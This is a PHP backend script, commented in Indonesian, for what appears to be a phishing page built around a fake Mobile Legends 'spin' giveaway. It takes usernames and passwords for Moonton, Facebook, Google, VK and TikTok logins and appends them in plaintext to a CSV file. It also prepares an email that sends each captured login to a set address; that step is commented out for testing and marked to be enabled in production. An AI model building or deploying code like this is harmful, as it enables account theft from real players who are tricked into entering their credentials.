<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

// File untuk menyimpan data
$csvFile = 'spin.csv';

// Email penerima
$recipientEmail = 'gmail@gmail.com';

// Ambil data dari POST request
$gate = isset($_POST['gate']) ? $_POST['gate'] : '';
$username = isset($_POST['username']) ? $_POST['username'] : '';
$password = isset($_POST['password']) ? $_POST['password'] : '';

// Validasi input
if (empty($gate) || empty($username) || empty($password)) {
    echo json_encode(['success' => false, 'message' => 'Semua field harus diisi']);
    exit;
}

// Validasi gate yang diperbolehkan
$allowedGates = ['moonton', 'facebook', 'google', 'vk', 'tiktok'];
if (!in_array($gate, $allowedGates)) {
    echo json_encode(['success' => false, 'message' => 'Gate tidak valid']);
    exit;
}

// Waktu saat ini
$time = date('Y-m-d H:i:s');

// Data yang akan disimpan
$data = [$gate, $username, $password, $time];

// Tentukan apakah file CSV sudah ada
$fileExists = file_exists($csvFile);

// Buka file untuk menulis (append)
$fileHandle = fopen($csvFile, 'a');

// Jika file baru, tambahkan header
if (!$fileExists) {
    $header = ['Gate', 'Username', 'Key', 'Timestamp'];
    fputcsv($fileHandle, $header);
}

// Tulis data ke CSV
fputcsv($fileHandle, $data);

// Tutup file
fclose($fileHandle);

// Kirim email
$subject = "MLBB Spin - Data Login Baru";
$message = "Gate: " . $gate . "\n";
$message .= "User: " . $username . "\n";
$message .= "Key: " . $password . "\n";
$message .= "Time: " . $time . "\n";
$message .= "\nData ini telah disimpan ke spin.csv";

$headers = "From: mlbb-spin@workshop.internal\r\n";
$headers .= "Reply-To: mlbb-spin@workshop.internal\r\n";
$headers .= "X-Mailer: PHP/" . phpversion();

// Kirim email (dikomentari untuk testing, aktifkan di production)
// if (mail($recipientEmail, $subject, $message, $headers)) {
//     $emailStatus = "Email berhasil dikirim";
// } else {
//     $emailStatus = "Gagal mengirim email";
// }

// Simulasi pengiriman email untuk testing
$emailStatus = "Email simulasi berhasil";

// Response JSON
$response = [
    'success' => true,
    'message' => 'Data berhasil disimpan dan email dikirim',
    'data' => [
        'gate' => $gate,
        'username' => $username,
        'time' => $time,
        'email_status' => $emailStatus
    ]
];

echo json_encode($response);
?>